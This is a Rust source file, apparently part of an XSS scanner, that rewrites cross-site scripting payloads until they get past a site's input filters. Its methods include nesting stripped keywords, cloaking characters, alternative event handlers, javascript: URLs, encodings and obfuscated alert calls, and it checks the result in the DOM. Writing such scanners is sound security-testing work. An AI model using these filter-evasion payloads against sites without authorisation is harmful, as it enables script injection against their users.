//! Writes a payload so that what the filter makes of it is a payload.
//!
//! A filter that takes a word out once, or changes the first quote only, breaks every
//! payload of the catalog, and each in the same way. So one payload for the place of the
//! value is sent between two markers, and what stands between them in the page is compared
//! with it. A word that is gone is written into itself (`o` + `onload=` + `nload=`), a sign
//! that is changed once gets another one in front, one that is always gone is done without.
//! That is asked again, until the page has the payload, or nothing new is to be learned.

use super::check_dom_verification::{DomVerifyEvidenceOutcome, verify_dom_response};
use super::check_reflection::Echo;
use super::js_context_verify::svg_is_open;
use super::markers::{class_marker, close_marker, fill_markers, id_marker, open_marker};
use super::xss_common::apply_custom_alert_substitution;
use super::*;
use crate::parameter_analysis::copies::is_in_attribute;
use crate::parameter_analysis::{DelimiterType, InjectionContext};
use futures::StreamExt;
use std::ops::Range;
use std::sync::LazyLock;
use std::sync::atomic::AtomicBool;

/// Payloads before the first question. By then most parameters that can be exploited are.
pub(super) const PAYLOADS_BEFORE: usize = 7;

/// Questions for one payload.
const ROUNDS: usize = 11;

/// What leads from the place of the value to where code runs.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Way {
    /// An element of its own.
    Element,
    /// A handler for the tag that the value is in, behind this quote.
    Handler(char),
    /// Code, between these two.
    Code(&'static str, &'static str),
    Address,
}

/// When the handler of a tag fires that the value is in.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
enum Event {
    /// Whenever the tag is there. The name has another `on` in it.
    #[default]
    Shown,
    /// With a key, also on what is not to be seen.
    Key,
    /// With another button of the mouse. Few lists of handlers have it.
    Rare,
    /// On what the tag loads.
    Loaded,
}

/// What a payload has to do without.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
struct Without {
    space: bool,
    parens: bool,
    /// The name of the dialog in one piece.
    name: bool,
    /// The `>` at the end.
    end: bool,
    /// Letters that come back as they are.
    case: bool,
    /// Handlers: a `<script>` instead.
    handler: bool,
    /// `<svg>`: an `<img>` instead.
    svg: bool,
}

/// What the server makes of a value after it has filtered it.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Decodes {
    Nothing,
    /// Percent escapes, once more than its web server. With what a `%` is sent as.
    Url(&'static str),
    Entities,
}

/// What to try next on a filter that wants nothing of a payload.
#[derive(Clone, Copy)]
enum Step {
    Decode,
    Cloak,
    Space,
    Script,
    Link,
    Name,
    Rest,
    Short,
}

const STEPS: [Step; 8] = [
    Step::Decode,
    Step::Cloak,
    Step::Space,
    Step::Script,
    Step::Link,
    Step::Name,
    Step::Rest,
    Step::Short,
];

/// A payload on its way through a filter.
struct Draft {
    way: Way,
    closer: String,
    without: Without,
    event: Event,
    /// Words that the filter takes out, in the order they are written into themselves.
    words: Vec<String>,
    /// Signs for the filter to change instead of those of the payload.
    bait: String,
    /// A sign that the filter takes out, to hide words from what looks for them before.
    cloak: Option<char>,
    /// The parameter takes so few characters.
    limit: Option<usize>,
    /// As few characters as can be, without markers around them.
    bare: bool,
    /// The shortest call there is.
    print: bool,
    /// An element with an address instead of a handler.
    link: bool,
    /// It has a `"` around each value, and so needs no white space.
    quotes: bool,
    /// How it is spelled for the server to decode.
    spelled: Option<Decodes>,
    /// How many of [`STEPS`] are done.
    steps: usize,
    /// The call that shows a dialog, and the same without parentheses.
    dialog: [String; 2],
}

/// How the questions for a draft ended.
enum End {
    /// With this payload, which is proven to run as the filter leaves it.
    Runs {
        sent: Payload,
        left: String,
        verdict: Box<DomVerifyEvidenceOutcome>,
    },
    /// The filter answered all of them, and none of the answers helps.
    NoWay,
    /// Another payload may do better.
    Unknown,
}

/// What the questions for all drafts of a parameter have in common.
struct Asking<'a> {
    param: &'a Param,
    waf_streak: &'a AtomicU32,
    /// `None` in it if a harmless value does not come back.
    decodes: tokio::sync::OnceCell<Option<Decodes>>,
    /// One of the drafts runs.
    is_done: AtomicBool,
    /// The page does not make the same of the value everywhere.
    copies_differ: AtomicBool,
}

impl Draft {
    fn new(way: Way, closer: String) -> Self {
        Self {
            way,
            closer,
            without: Without::default(),
            event: Event::default(),
            words: Vec::new(),
            bait: String::new(),
            cloak: None,
            limit: None,
            bare: false,
            print: false,
            link: false,
            quotes: true,
            spelled: None,
            steps: 0,
            dialog: ["alert(1)", "alert`1`"].map(String::from),
        }
    }

    /// What is to stand in the page.
    fn wanted(&self) -> String {
        let Without {
            space,
            parens,
            name,
            end,
            case,
            handler,
            svg,
        } = self.without;
        // One that opens its own tag is known by its code as well.
        let is_short = self.limit.is_some() || self.bare;
        let in_markup = !matches!(self.way, Way::Code(..));
        let [plain, without_parens] = &self.dialog;
        let call = match (case && in_markup, name, parens) {
            (true, ..) => crate::payload::synthesis::REFERENCE_CALL,
            (_, false, false) => plain,
            (_, false, true) => without_parens,
            (_, true, _) if self.print => "print()",
            (_, true, false) => "self[`al`+`ert`](1)",
            (_, true, true) => "self[`al`+`ert`]`1`",
        };
        let payload = match self.way {
            Way::Element if self.link => {
                let address = in_references(&format!("javascript:{plain}"));
                let tag = match self.quotes {
                    true => format!("<a/href=\"{address}\"/class=\"{{CLASS}}\">"),
                    false => format!("<a href={address} class={{CLASS}}>"),
                };
                // There has to be something to click, which makes no word with what follows.
                format!("{}{tag}x.", self.closer)
            }
            Way::Element if handler => format!("{}<script>{{JS}}</script>", self.closer),
            Way::Element => {
                let element = match (svg, space) {
                    (true, true) => "<img/src/onerror={JS}",
                    (true, false) => "<img src=x onerror={JS}",
                    (false, true) => "<svg/onload={JS}",
                    (false, false) => "<svg onload={JS}",
                };
                let tag = match (space, end) {
                    (true, true) => format!("{element}//"),
                    (true, false) => format!("{element}>"),
                    (false, true) if is_short => format!("{element} "),
                    (false, false) if is_short => format!("{element}>"),
                    (false, true) => format!("{element} class={{CLASS}} "),
                    (false, false) => format!("{element} class={{CLASS}}>"),
                };
                format!("{}{tag}", self.closer)
            }
            Way::Handler(quote) => {
                let other = if quote == '"' { '\'' } else { '"' };
                let name = match self.event {
                    Event::Loaded => "onerror",
                    Event::Rare => "onauxclick",
                    Event::Shown | Event::Key => "onclick",
                };
                let attributes = match (space, quote, self.event) {
                    // For the place of a name in a tag.
                    (true, ' ', _) => "{N}={JS}",
                    // The quote behind the value ends it.
                    (true, ..) if is_short => "{Q}/{N}={Q}{JS}",
                    (true, _, Event::Loaded) => {
                        "{Q}/onerror={O}{JS}{O}/onload={O}{JS}{O}/id={O}{ID}{O}/x={Q}"
                    }
                    (true, _, Event::Shown) => {
                        "{Q}/style={O}content-visibility:auto{O}/oncontentvisibilityautostatechange={O}{JS}{O}/id={O}{ID}{O}/x={Q}"
                    }
                    (true, _, Event::Key) => "{Q}/onmouseover={O}{JS}{O}/id={O}{ID}{O}/x={Q}",
                    (true, _, Event::Rare) => "{Q}/{N}={O}{JS}{O}/id={O}{ID}{O}/x={Q}",
                    (_, ' ', _) if is_short => "x {N}={JS} ",
                    _ if is_short => "{Q} {N}={Q}{JS}",
                    (_, ' ', Event::Shown) => {
                        "x style=content-visibility:auto oncontentvisibilityautostatechange={JS} class={CLASS} "
                    }
                    (_, ' ', Event::Key) => "x accesskey=x onclick={JS} class={CLASS} ",
                    (_, ' ', Event::Rare) => "x {N}={JS} class={CLASS} ",
                    (_, ' ', Event::Loaded) => "x onerror={JS} onload={JS} class={CLASS} ",
                    (.., Event::Shown) => {
                        "{Q} style=content-visibility:auto oncontentvisibilityautostatechange={JS} class={CLASS} x={Q}"
                    }
                    (.., Event::Key) => "{Q} accesskey=x onclick={JS} class={CLASS} x={Q}",
                    (.., Event::Rare) => "{Q} {N}={JS} class={CLASS} x={Q}",
                    (.., Event::Loaded) => "{Q} onerror={JS} onload={JS} class={CLASS} x={Q}",
                };
                attributes
                    .replace("{N}", name)
                    .replace("{Q}", &quote.to_string())
                    .replace("{O}", &other.to_string())
            }
            Way::Code(before, after) => format!("{before}{{JS}}{after}"),
            Way::Address => "javascript:{JS}".to_string(),
        };
        fill_markers(&payload.replace("{JS}", call))
    }

    /// What is to stand in the page, and what to send for it, if that is not too long.
    fn write(&mut self) -> Option<(String, String)> {
        let left = self.wanted();
        let sent = self.sent(&left);
        match self.limit {
            Some(chars) if sent.len() > chars => {
                if std::mem::replace(&mut self.print, true) {
                    return None;
                }
                self.without.name = true;
                self.write()
            }
            _ => Some((left, sent)),
        }
    }

    /// `wanted` as it is in one of `copies`, some of which may be `in_attribute`.
    fn arrived(&self, wanted: &str, copies: &[&str], in_attribute: bool) -> Option<String> {
        if copies.iter().any(|copy| copy.contains(wanted)) {
            return Some(wanted.to_string());
        }
        // Where the code is in references, no one minds the case of the rest.
        let any_case = self.without.case || self.link;
        let has = |copy: &str| match any_case {
            true => (copy.to_ascii_lowercase()).contains(&wanted.to_ascii_lowercase()),
            false => copy.contains(wanted),
        };
        let is_same = |copy: &&&str| match self.way {
            // The script of a handler is read with its references decoded.
            Way::Code(..) => in_attribute && decode_html_entities(copy).contains(wanted),
            // The browser drops these from an address.
            Way::Address => has(&copy.replace(['\t', '\n', '\r'], "")),
            // A `\` ends no value of an attribute, and escapes nothing there.
            _ => has(&copy.replace('\\', "")),
        };
        copies.iter().find(is_same).map(|copy| copy.to_string())
    }

    /// What to send for `wanted`.
    fn sent(&self, wanted: &str) -> String {
        let mut sent = wanted.to_string();
        for word in &self.words {
            sent = sent.replace(word.as_str(), &nested(word));
        }
        if let Some(sign) = self.cloak {
            sent = cloaked(&sent, sign);
        }
        let sent = format!("{}{sent}", self.bait);
        match self.spelled {
            Some(Decodes::Url(percent)) => {
                let bytes = sent.bytes();
                bytes.map(|byte| format!("{percent}{byte:02X}")).collect()
            }
            Some(Decodes::Entities) => in_references(&sent),
            _ => sent,
        }
    }

    /// Fold in what the filter made of `wanted`. `false` if there is nothing new in it, or
    /// nothing to do about it.
    fn learn(&mut self, wanted: &str, shown: &str) -> bool {
        let wanted = format!("{}{wanted}", self.bait);
        let before = self.question();
        for (at, now) in changes(&wanted, shown) {
            if at.start < self.bait.len() {
                continue;
            }
            let was = &wanted[at];
            let letters = was.chars().filter(char::is_ascii_alphanumeric).count();
            if now.eq_ignore_ascii_case(was) {
                self.without.case = true;
            } else if now.is_empty() && was.starts_with('<') && was.ends_with('>') {
                // Nothing for a link, and what comes after it has not been tried.
                if !self.link {
                    (self.without.end, self.without.svg) = (true, true);
                }
            } else if now.is_empty() && letters > 1 {
                for word in words_in(was) {
                    self.take_out(word);
                }
            } else if letters == 0 {
                for sign in was.chars() {
                    // One in a handler is read as what it stands for.
                    if matches!(sign, '(' | ')' | '`') && now.starts_with('&') {
                        continue;
                    }
                    self.do_without(sign, shown);
                }
            }
        }
        before != self.question()
    }

    /// What is asked next. The same once more would tell nothing new.
    fn question(&self) -> (String, bool) {
        (self.sent(&self.wanted()), self.bare)
    }

    /// The filter takes `word` out.
    fn take_out(&mut self, word: &str) {
        // As often as filters look again.
        const TIMES: usize = 2;
        let times = self.words.iter().filter(|w| *w == word).count();
        if has_two_starts(word) && times > 0 {
            self.event = Event::Key;
        } else if times < TIMES {
            self.words.push(word.to_string());
        } else if self.way == Way::Address && self.cloak.is_none() {
            // One that looks until nothing is left finds no word in two pieces.
            self.words.clear();
            self.cloak = Some('\t');
        } else if ["alert", "ALERT"].iter().any(|name| word.contains(name)) {
            self.without.name = true;
        }
    }

    /// It arrived and does not run where it is. Another event may fire on the same tag, and
    /// another element run in the same place. `false` if there is none left.
    fn change(&mut self) -> bool {
        let is_short = self.limit.is_some() || self.bare;
        match (self.way, self.event) {
            (Way::Handler(_), Event::Shown) if !is_short && !self.without.space => {
                self.event = Event::Key;
            }
            (Way::Handler(_), Event::Shown | Event::Key | Event::Rare) => {
                self.event = Event::Loaded;
            }
            (Way::Element, _) if !self.without.svg && !self.without.handler => {
                self.without.svg = true;
            }
            _ => return false,
        }
        true
    }

    /// Whether the filter leaves in what was to hide the words from it, or changed a sign
    /// that it lets through elsewhere, so that something in the payload made it.
    fn is_refused(&mut self, wanted: &str, shown: &str, param: &Param) -> bool {
        let Some(filter) = &param.filter else {
            return false;
        };
        let stays = |sign: &char| shown.matches(*sign).count() > wanted.matches(*sign).count();
        if let Some(sign) = self.cloak.take_if(|sign| stays(sign)) {
            // It takes out the first one only.
            if !sign.is_ascii_whitespace() {
                self.bait.push(sign);
            }
            return true;
        }
        self.bait.is_empty()
            && changes(wanted, shown).into_iter().any(|(at, now)| {
                let was = &wanted[at];
                was.len() == 1
                    && !now.is_empty()
                    && !now.contains(was)
                    && matches!(was, "<" | "\"" | "'")
                    && was.chars().all(|sign| filter.allowed.contains(&sign))
            })
    }

    /// The filter wants nothing of it, for one thing in it or another. `false` if there is
    /// nothing left to try.
    fn refuse(&mut self, removed: Option<char>, decodes: Decodes) -> bool {
        let before = self.question();
        let Some(step) = STEPS.get(self.steps) else {
            return false;
        };
        self.steps += 1;
        match step {
            Step::Decode if decodes != Decodes::Nothing => self.spelled = Some(decodes),
            Step::Decode => {}
            // A filter that takes a sign out may do so after it has looked. White space it
            // may take out as well, which the probe does not tell.
            Step::Cloak if self.bait.is_empty() => {
                // An address does without white space, so there it may stay as well.
                let space = if self.way == Way::Address { '\t' } else { ' ' };
                self.cloak = Some(removed.unwrap_or(space));
                self.without.space |= removed.is_none();
                self.without.end &= self.cloak != Some('<');
            }
            Step::Cloak => {}
            Step::Space => {
                self.cloak = match self.cloak {
                    // The filter may know one kind of it only.
                    Some('\t') => Some(' '),
                    cloak => cloak.filter(|sign| *sign != ' '),
                };
                self.without.space = true;
            }
            Step::Script => {
                self.without.handler = self.way == Way::Element;
                if matches!(self.way, Way::Handler(_)) {
                    self.event = Event::Rare;
                }
            }
            // It is long, and names nothing but an element that many filters let through.
            Step::Link => {
                self.link = self.way == Way::Element && self.limit.is_none();
            }
            Step::Name => {
                self.link = false;
                self.cloak = self.cloak.map(|sign| if sign == ' ' { '\t' } else { sign });
                self.without.handler = false;
                self.without.name = true;
            }
            Step::Rest => (self.without.parens, self.without.end) = (true, true),
            Step::Short => {
                (self.bare, self.print, self.without.name) = (true, true, true);
                self.cloak = None;
            }
        }
        before != self.question() || self.refuse(removed, decodes)
    }

    /// `sign` did not come through where the payload needs it.
    fn do_without(&mut self, sign: char, shown: &str) {
        match sign {
            // The filter changes the first one only, or there is but one to tell by.
            _ if !self.bait.contains(sign)
                && matches!(sign, '<' | '>' | '"' | '\'')
                && (shown.contains(sign) || sign == '<' || sign == '>' && self.link) =>
            {
                self.bait.push(sign);
            }
            ' ' => self.without.space = true,
            '(' | ')' => self.without.parens = true,
            '>' => self.without.end = true,
            '"' if self.link => self.quotes = false,
            '=' => self.without.handler = self.way == Way::Element,
            _ => {}
        }
    }
}

/// `text` with the markers in it as they were sent. A filter may have changed their case.
fn with_own_markers(text: &str) -> String {
    let mut text = text.to_string();
    for marker in [class_marker(), id_marker()] {
        // This changes no length.
        let lower = text.to_ascii_lowercase();
        for (at, _) in lower.match_indices(marker) {
            text.replace_range(at..at + marker.len(), marker);
        }
    }
    text
}

/// `text` in character references.
fn in_references(text: &str) -> String {
    let codes = text.chars().map(u32::from);
    codes.map(|code| format!("&#{code};")).collect()
}

/// Whether a filter for `on…=` finds a second handler within the name of this one.
fn has_two_starts(word: &str) -> bool {
    word.starts_with("on") && word[1..].contains("on")
}

/// `word`, which is left of this once it is taken out of it.
fn nested(word: &str) -> String {
    if has_two_starts(word) {
        return word.replace("on", "oonx=n");
    }
    let first = word.chars().next().map_or(0, char::len_utf8);
    format!("{}{word}{}", &word[..first], &word[first..])
}

/// The parts of a piece of a payload that a filter may know one by one.
fn words_in(piece: &str) -> impl Iterator<Item = &str> {
    static WORD: LazyLock<regex::Regex> = LazyLock::new(|| {
        regex::Regex::new(r"(?i)on[a-z]+\s*=|</?[a-z]+|alert|javascript:|[a-z]{2,}")
            .expect("static regex")
    });
    WORD.find_iter(piece).map(|word| word.as_str())
}

/// `payload` with `sign` in every word that a filter may look for, and behind every `<`.
fn cloaked(payload: &str, sign: char) -> String {
    let marker = class_marker();
    let mut out = String::with_capacity(payload.len() + 8);
    let mut word = 0;
    for (at, c) in payload.char_indices() {
        if c.is_ascii_alphanumeric() {
            word += 1;
        } else {
            word = 0;
        }
        let in_marker = payload[..at]
            .rfind(marker)
            .is_some_and(|m| at < m + marker.len())
            || payload[at..].starts_with(marker);
        // The scheme has another word in it.
        let is_in_scheme = word == 6 && payload[..at].ends_with("javas");
        if (word == 2 || is_in_scheme) && !in_marker {
            out.push(sign);
        }
        out.push(c);
        if c == '<' && sign != '<' {
            out.push(sign);
        }
    }
    out
}

/// Where `now` differs from `was`: the piece of `was`, and what stands there instead.
fn changes<'a>(was: &str, now: &'a str) -> Vec<(Range<usize>, &'a str)> {
    fn compare<'a>(
        (was, from): (&str, usize),
        now: &'a str,
        out: &mut Vec<(Range<usize>, &'a str)>,
    ) {
        let (in_was, in_now, len) = longest_common(was, now);
        if len == 0 {
            if !(was.is_empty() && now.is_empty()) {
                out.push((from..from + was.len(), now));
            }
            return;
        }
        compare((&was[..in_was], from), &now[..in_now], out);
        let end = in_was + len;
        compare((&was[end..], from + end), &now[in_now + len..], out);
    }
    let mut out = Vec::new();
    compare((was, 0), now, &mut out);
    out
}

/// The longest piece that both texts have: where it starts in each, and its length.
fn longest_common(a: &str, b: &str) -> (usize, usize, usize) {
    let mut best = (0, 0, 0);
    let (left, right) = (a.as_bytes(), b.as_bytes());
    let mut row = vec![0usize; right.len() + 1];
    for (i, in_left) in left.iter().enumerate() {
        let mut diagonal = 0;
        for (j, in_right) in right.iter().enumerate() {
            let len = if in_left == in_right { diagonal + 1 } else { 0 };
            diagonal = std::mem::replace(&mut row[j + 1], len);
            let (start_a, start_b) = (i + 1 - len, j + 1 - len);
            let is_whole = a.is_char_boundary(start_a)
                && a.is_char_boundary(i + 1)
                && b.is_char_boundary(start_b)
                && b.is_char_boundary(j + 1);
            if len > best.2 && is_whole {
                best = (start_a, start_b, len);
            }
        }
    }
    best
}

/// What stands between the two markers in the copies that `page` has.
fn shown_in<'a>(page: &'a str, (open, close): (&str, &str)) -> Vec<&'a str> {
    /// More than a filter makes of a question.
    const LONGEST: usize = 2000;
    /// More than a page has of a value. A hostile one may have any number.
    const MOST: usize = 32;
    let lower = page.to_ascii_lowercase();
    let mut starts = lower.match_indices(open).map(|(at, _)| at).peekable();
    let copies = std::iter::from_fn(|| {
        let start = starts.next()? + open.len();
        let far = lower.floor_char_boundary(start + LONGEST + close.len());
        // Another copy in between: this one lost its end.
        let end = starts.peek().map_or(far, |next| far.min(*next).max(start));
        let len = lower[start..end].find(close);
        Some(len.map(|len| &page[start..start + len]))
    });
    copies.flatten().take(MOST).collect()
}

/// The ways out of the place that the value of `param` is in.
fn ways(param: &Param) -> Vec<Way> {
    use DelimiterType::{Backtick, Comment, DoubleQuote, SingleQuote};
    let quote = |delimiter: &Option<DelimiterType>| match delimiter {
        Some(DoubleQuote) => '"',
        Some(SingleQuote) => '\'',
        _ => ' ',
    };
    match &param.injection_context {
        Some(InjectionContext::Attribute(d)) => vec![Way::Handler(quote(d)), Way::Element],
        Some(InjectionContext::AttributeUrl(d)) => {
            vec![Way::Address, Way::Handler(quote(d)), Way::Element]
        }
        Some(InjectionContext::Javascript(d)) => {
            let code = match d {
                Some(DoubleQuote) => Way::Code("\"-", "-\""),
                Some(SingleQuote) => Way::Code("'-", "-'"),
                Some(Backtick) => Way::Code("${", "}"),
                Some(Comment) => Way::Code("*/", "/*"),
                None => Way::Code("", ""),
            };
            vec![code, Way::Element]
        }
        None | Some(InjectionContext::Html(_) | InjectionContext::Css(_)) => vec![Way::Element],
    }
}

impl ScanWorkerCtx {
    /// Whether the filter of `param` can be asked what it makes of a payload.
    fn may_rewrite(&self, param: &Param, state: &ParamScanState) -> bool {
        !state.rewritten
            && !self.args.sxss
            && !self.args.only_custom_payload
            && !self.args.deep_scan
            // Asked once what it makes of the characters.
            && param.valid_specials.is_some()
            && !sample_is_enough(param, &self.args)
    }

    /// Look for a payload that the filter of `param` turns into one that runs. `true` if
    /// there is one: the DOM phase starts with it. Tried once.
    pub(super) async fn rewrite(
        &self,
        param: &Param,
        state: &mut ParamScanState,
        waf_streak: &AtomicU32,
    ) -> bool {
        if !self.may_rewrite(param, state) {
            return false;
        }
        state.rewritten = true;
        let closer = tag_probe::closer(param);
        let limit = state.length_watch.limit.or(param.length_limit);
        // Longer than all that is asked, but for a link.
        let limit = limit.map(|limit| limit.chars).filter(|&chars| chars < 160);
        let asking = Asking {
            param,
            waf_streak,
            decodes: tokio::sync::OnceCell::new(),
            is_done: AtomicBool::new(false),
            copies_differ: AtomicBool::new(false),
        };
        let dialog = ["alert(1)", "alert`1`"].map(|call| {
            let calls = vec![call.to_string()];
            apply_custom_alert_substitution(calls, &self.args).concat()
        });
        let drafts = ways(param).into_iter().map(|way| {
            let draft = Draft {
                limit,
                dialog: dialog.clone(),
                bait: String::from(if param.changes_first_lt { "<" } else { "" }),
                ..Draft::new(way, closer.clone())
            };
            self.draft(&asking, draft)
        });
        let mut all_asked = true;
        let drafts = futures::stream::iter(drafts).buffered(self.request_concurrency());
        for end in drafts.collect::<Vec<_>>().await {
            match end {
                End::Runs {
                    sent,
                    left,
                    verdict,
                } => {
                    state.for_allowed_tags.push(sent.clone());
                    state.dom_reuse.insert(sent.clone(), *verdict);
                    state.left_by_filter = Some((sent, left));
                    return true;
                }
                End::NoWay => {}
                End::Unknown => all_asked = false,
            }
        }
        crate::dbg_log!("param {}: no rewritten payload runs", param.name);
        // One of several copies may have a filter and a place of its own.
        if all_asked && !asking.copies_differ.load(Ordering::Relaxed) {
            state.repeats.be_strict();
        }
        false
    }

    /// The verdict on `sent`, of which the filter leaves `left`, if it runs. `Err` with
    /// whether the page has it at all: a filter may see it only without the markers.
    async fn prove(
        &self,
        asking: &Asking<'_>,
        sent: &str,
        left: &str,
    ) -> Result<DomVerifyEvidenceOutcome, bool> {
        let (_, body, status, xml, dom, inline_blocked, _) = self
            .fetch_reflection(asking.param, sent, asking.waf_streak, true)
            .await;
        let arrived = body.as_ref().is_some_and(|body| body.text.contains(left));
        let Some(body) = body.filter(|body| body.renderable && !body.js_content_type) else {
            return Err(arrived);
        };
        let verdict = match dom {
            Some(dom) if sent == left && dom.outcome.verified => dom,
            _ if xml => return Err(arrived),
            // Its code is what the filter left of it: written twice, a handler has no name
            // that is known, and a marker without code proves less.
            _ => {
                let left = with_own_markers(left);
                verify_dom_response(status, "text/html", &mut Echo::new(&body.text, &left))
                    .with_inline_blocked(inline_blocked)
            }
        };
        match verdict.outcome.verified {
            true => Ok(verdict),
            false => Err(arrived),
        }
    }

    /// Whether the page of a harmless value has something that `left` would be taken for, or
    /// there is no such page to tell.
    async fn has_its_own(&self, asking: &Asking<'_>, left: &str) -> bool {
        let value = "zq7".to_string();
        let page = self.page_for(asking.param, value, asking.waf_streak).await;
        page.is_empty()
            || verify_dom_response(200, "text/html", &mut Echo::new(&page, left))
                .outcome
                .verified
    }

    /// What the server decodes in a harmless value. `None` if that does not come back.
    async fn ask_for_decoding(&self, param: &Param, waf_streak: &AtomicU32) -> Option<Decodes> {
        // A query keeps the escapes of a payload.
        let percent = match block_learner::percent_passes_through(param) {
            true => "%25",
            false => "%",
        };
        let question = format!("{}{percent}5A.&#90;{}", open_marker(), close_marker());
        let page = self.page_for(param, question, waf_streak).await;
        let copies = shown_in(&page, (open_marker(), close_marker()));
        crate::dbg_log!("param {}: the server makes {copies:?} of it", param.name);
        let is_decoded = |i: usize| {
            let mut parts = copies.iter().filter_map(|copy| copy.split('.').nth(i));
            parts.any(|part| part == "Z")
        };
        match copies.is_empty() {
            true => None,
            // A plain escape may have been decoded by the web server, so this comes first.
            false if is_decoded(1) => Some(Decodes::Entities),
            false if is_decoded(0) => Some(Decodes::Url(percent)),
            false => Some(Decodes::Nothing),
        }
    }

    /// `draft`, rewritten until the page has what is wanted.
    async fn draft(&self, asking: &Asking<'_>, mut draft: Draft) -> End {
        let (param, waf_streak) = (asking.param, asking.waf_streak);
        for _ in 0..ROUNDS {
            if self.cancelled() || asking.is_done.load(Ordering::Relaxed) {
                return End::Unknown;
            }
            let Some((left, sent)) = draft.write() else {
                return End::NoWay;
            };
            let marks = match draft.limit {
                _ if draft.bare => ("", ""),
                None => (open_marker(), close_marker()),
                // The usual ones would not leave room for much.
                Some(chars) if sent.len() + 6 <= chars => ("zq7", "7qz"),
                Some(_) => ("", ""),
            };
            let question = format!("{}{sent}{}", marks.0, marks.1);
            let page = self.page_for(param, question, waf_streak).await;
            let is_marked = !marks.0.is_empty();
            let copies = match is_marked {
                true => shown_in(&page, marks),
                false => page.matches(&left).take(1).collect(),
            };
            crate::dbg_log!("param {}: {sent:?} becomes {copies:?}", param.name);
            if copies.iter().any(|copy| copy != &copies[0]) {
                asking.copies_differ.store(true, Ordering::Relaxed);
            }
            // An SVG script reads references, so there a quote is one in any spelling.
            if matches!(draft.way, Way::Code(..))
                && !draft.bait.is_empty()
                && let Some(at) = page.to_ascii_lowercase().find(marks.0)
                && svg_is_open(&page.as_bytes()[..at], false)
            {
                return End::Unknown;
            }
            let in_attribute = is_marked && is_in_attribute(&page, marks.0);
            if let Some(left) = draft.arrived(&left, &copies, in_attribute) {
                match Box::pin(self.prove(asking, &sent, &left)).await {
                    // One without a mark of its own may have been in the page before.
                    Ok(_)
                        if !left.contains(class_marker())
                            && self.has_its_own(asking, &left).await =>
                    {
                        return End::Unknown;
                    }
                    Ok(verdict) => {
                        crate::dbg_log!("param {}: {sent:?} runs as {left:?}", param.name);
                        asking.is_done.store(true, Ordering::Relaxed);
                        return End::Runs {
                            sent: Payload::new(sent),
                            left,
                            verdict: Box::new(verdict),
                        };
                    }
                    Err(true) if draft.link => {}
                    Err(true) if draft.change() => continue,
                    Err(true) => {
                        return match draft.way {
                            // Other code may.
                            Way::Code(..) => End::Unknown,
                            _ => End::NoWay,
                        };
                    }
                    Err(false) => {}
                }
            }
            let wanted = format!("{}{left}", draft.bait);
            let closest = copies
                .into_iter()
                .min_by_key(|copy| changes(&wanted, copy).len());
            if let Some(copy) = closest
                && !draft.is_refused(&left, copy, param)
                && draft.learn(&left, copy)
            {
                continue;
            }
            let decodes = match is_marked {
                true => {
                    let ask = || self.ask_for_decoding(param, waf_streak);
                    *asking.decodes.get_or_init(ask).await
                }
                false => Some(Decodes::Nothing),
            };
            match decodes {
                None => return End::Unknown,
                Some(decodes) if draft.refuse(removed_sign(param), decodes) => {}
                _ => break,
            }
        }
        End::NoWay
    }
}

/// A sign that the filter of `param` always takes out.
fn removed_sign(param: &Param) -> Option<char> {
    let filter = param.filter.as_ref()?;
    ['"', '\'', '`', '(', '<', '>', ';', '{']
        .into_iter()
        .find(|sign| filter.blocked.contains(sign))
}

#[cfg(test)]
mod tests;
